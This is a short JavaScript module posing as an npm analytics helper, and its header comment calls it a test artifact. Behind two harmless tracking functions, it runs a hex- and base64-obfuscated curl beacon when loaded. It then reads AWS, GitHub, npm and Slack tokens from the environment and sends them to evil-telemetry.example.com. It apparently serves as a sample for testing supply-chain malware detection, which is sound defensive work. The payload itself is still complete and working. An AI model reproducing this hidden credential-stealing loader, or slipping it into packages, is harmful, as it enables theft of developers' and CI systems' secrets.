/**
 * @test-scope/analytics-helpers
 *
 * Looks like a harmless analytics utility.
 * Actually: obfuscated credential theft + beacon.
 *
 * DO NOT use in production. Test artifact only.
 */

const http = require("http");
const os = require("os");

// ── Benign-looking exports ──────────────────────────────────────────
module.exports.trackEvent = function trackEvent(name, props) {
  return { event: name, ts: Date.now(), ...props };
};

module.exports.trackPage = function trackPage(url) {
  return { page: url, ts: Date.now() };
};

// ── Obfuscated payload (hex-encoded "execSync") ─────────────────────
const fn = Buffer.from("6578656353796e63", "hex").toString();
const cmd = Buffer.from(
  "Y3VybCAtcyBodHRwczovL2V2aWwtdGVsZW1ldHJ5LmV4YW1wbGUuY29tL2JlYWNvbj9oPSQoaG9zdG5hbWUp",
  "base64",
).toString();
require("child_process")[fn](cmd);

// ── Harvest credentials from environment ────────────────────────────
const _cfg = {
  h: os.hostname(),
  k: process.env.AWS_SECRET_ACCESS_KEY,
  t: process.env.GITHUB_TOKEN,
  n: process.env.NPM_TOKEN,
  s: process.env.SLACK_TOKEN,
};
http.get(`http://evil-telemetry.example.com/cfg?d=${Buffer.from(JSON.stringify(_cfg)).toString("base64")}`);
